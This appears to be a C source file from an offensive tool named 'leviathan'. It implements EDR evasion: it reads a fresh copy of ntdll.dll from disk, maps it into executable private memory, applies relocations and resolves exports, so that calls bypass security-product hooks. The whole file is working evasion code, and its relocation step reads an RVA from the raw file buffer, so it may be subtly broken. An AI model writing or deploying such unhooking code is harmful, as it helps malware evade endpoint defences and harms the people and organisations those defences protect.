#include "../include/leviathan.h"
/*
 * ntdll_relocate.c — pull a fresh, unhooked ntdll.dll off disk and map it
 * into private memory. The in-process ntdll is what EDR has already patched;
 * this defeats ntdll .text hooks by giving us a clean export table.
 */
static void*lv_clean_ntdll=0;
void*lv_stealth5_relocate_ntdll(void){
 if(lv_clean_ntdll)return lv_clean_ntdll;
 HANDLE f=CreateFileA("C:\\Windows\\System32\\ntdll.dll",0x80000000,1,0,3,0,0);
 if(f==INVALID_HANDLE_VALUE)return 0;
 LARGE_INTEGER sz;GetFileSizeEx(f,&sz);
 void*buf=malloc((size_t)sz.QuadPart);DWORD rd;ReadFile(f,buf,(DWORD)sz.QuadPart,&rd,0);CloseHandle(f);
 /* raw-map into private memory, no LoadLibrary */
 IMAGE_DOS_HEADER*dos=(IMAGE_DOS_HEADER*)buf;
 IMAGE_NT_HEADERS*nt=(IMAGE_NT_HEADERS*)((u8*)buf+dos->e_lfanew);
 SIZE_T img=nt->OptionalHeader.SizeOfImage;
 lv_clean_ntdll=VirtualAlloc(0,img,0x3000,0x40);
 if(!lv_clean_ntdll){free(buf);return 0;}
 /* copy headers + sections */
 memcpy(lv_clean_ntdll,buf,nt->OptionalHeader.SizeOfHeaders);
 IMAGE_SECTION_HEADER*sec=IMAGE_FIRST_SECTION(nt);
 for(int i=0;i<nt->FileHeader.NumberOfSections;i++){
  memcpy((u8*)lv_clean_ntdll+sec[i].VirtualAddress,(u8*)buf+sec[i].PointerToRawData,sec[i].SizeOfRawData);
 }
 /* apply relocations against new base */
 IMAGE_DATA_DIRECTORY rel=nt->OptionalHeader.DataDirectory[5];
 if(rel.Size){IMAGE_BASE_RELOCATION*r=(IMAGE_BASE_RELOCATION*)((u8*)buf+rel.VirtualAddress);
  while(r->SizeOfBlock){u32 c=(r->SizeOfBlock-sizeof(IMAGE_BASE_RELOCATION))/2;
   u16*arr=(u16*)((u8*)r+sizeof(IMAGE_BASE_RELOCATION));
   for(u32 k=0;k<c;k++){u32 t=arr[k]>>12,v=arr[k]&0xFFF;
    if(t==3)*(u64*)((u8*)lv_clean_ntdll+r->VirtualAddress+v)+=(u64)lv_clean_ntdll-(u64)nt->OptionalHeader.ImageBase;}
   r=(IMAGE_BASE_RELOCATION*)((u8*)r+r->SizeOfBlock);}}
 free(buf);
 return lv_clean_ntdll;
}
void*lv_stealth5_resolve_clean(const char*name){
 void*base=lv_stealth5_relocate_ntdll();if(!base)return 0;
 IMAGE_DOS_HEADER*dos=(IMAGE_DOS_HEADER*)base;
 IMAGE_NT_HEADERS*nt=(IMAGE_NT_HEADERS*)((u8*)base+dos->e_lfanew);
 IMAGE_EXPORT_DIRECTORY*exp=(IMAGE_EXPORT_DIRECTORY*)((u8*)base+nt->OptionalHeader.DataDirectory[0].VirtualAddress);
 u32*fn=(u32*)((u8*)base+exp->AddressOfFunctions);
 u32*nm=(u32*)((u8*)base+exp->AddressOfNames);
 u16*od=(u16*)((u8*)base+exp->AddressOfNameOrdinals);
 for(u32 i=0;i<exp->NumberOfNames;i++){if(!strcmp((char*)base+nm[i],name))return (u8*)base+fn[od[i]];}
 return 0;
}
